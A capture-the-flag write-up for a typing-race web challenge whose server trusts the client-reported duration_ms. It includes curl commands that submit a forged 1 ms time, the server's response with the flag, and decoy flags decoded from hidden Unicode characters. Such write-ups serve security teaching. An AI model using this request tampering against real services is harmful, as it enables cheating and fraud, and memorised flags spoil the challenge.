---
title: "Faking the reported time | BSides Algiers 2k26 mechanical keyboard writeup"
summary: "A typing-speed page where you must beat the top score of 50,000 wpm. The client reports its own elapsed time, so I sent duration_ms as 1 straight to the API and got the flag."
comment: "It's over the moment you let users report their own time. Just send 1 as duration_ms and you're in first place. I had to laugh."
---

A writeup of "mechanical keyboard", a warmup challenge from BSides Algiers 2k26 CTF. The browser measures the elapsed time itself and sends it. So you can beat the record just by changing that value.

> my keyboard has a gaming mode so this should be easy

- Connection: `https://warmup-mechanical-keyboard.challenges.bsides.shellmates.club`
- Files: none
- Flag: `shellmates{MY_KEYB04RD_H4S_M0RE_H0RSEP0WER_THAN_Y0UR_ENT1RE_GAM1NG_SETUP}`

## First look

A page for competing on typing speed. The top of the leaderboard is 50,000 wpm (words per minute). No human hand can reach that.

Reading `/static/game.js`, which the page loads, there were only two requests.

```js
// Get the text
const res = await fetch("/api/race", { cache: "no-store" });
const data = await res.json();
race = data.race;      // signed token
text = data.text;      // text to type

// Send the result when done typing
const durationMs = Math.round(finishedAt - startedAt);
fetch("/api/result", {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify({ race, text: typed, duration_ms: durationMs }),
});
```

## The hole

The browser measures the elapsed time `duration_ms` itself and sends it. The server checks that the text matches, but not whether the time is real.

The code that blocks pasting (stopping `paste` and `drop`) is also only on the page side. It does not matter if you call the API directly.

## Solution

1. Get `race` and `text` with `GET /api/race` (also save the cookies). The text was 247 characters.
2. Send `race` and `text` as received to `POST /api/result`, with `duration_ms` set to `1`.
3. The response contains the flag.

## Script highlights and output

```sh
U=https://warmup-mechanical-keyboard.challenges.bsides.shellmates.club
curl -s -c mk.jar $U/api/race -o race.json
python3 -I -c "
import json
d=json.load(open('race.json'))
json.dump({'race':d['race'],'text':d['text'],'duration_ms':1},open('res.json','w'))"
curl -s -b mk.jar -X POST -H 'Content-Type: application/json' --data @res.json $U/api/result
```

```
{"beat":true,"flag":"shellmates{MY_KEYB04RD_H4S_M0RE_H0RSEP0WER_THAN_Y0UR_ENT1RE_GAM1NG_SETUP}","message":"New record. thock_prophet has been informed.","record":50000,"wpm":2964000}
```

It counted as typing 247 characters in 1 millisecond, which works out to 2,964,000 wpm.

## Pitfalls and takeaways

- The page HTML had two flag-shaped strings hidden in invisible characters.
  - After the "leaderboard" heading, in Unicode tag characters (the U+E0000 range): `shellmates{mk_l34d3rb04rd_r34d_wh0l3s4l3}`
  - After the controls description, in zero-width characters (read U+200B as 0 and U+200C as 1): `shellmates{mk_h1nt_l1n3_r34d_b1t_by_b1t}`
  - Neither is the result of solving the challenge. They are decoys you can pick up just by reading the whole page. I did not submit them.
- Check first whether the client is made to send values the server should not trust, such as scores or times.
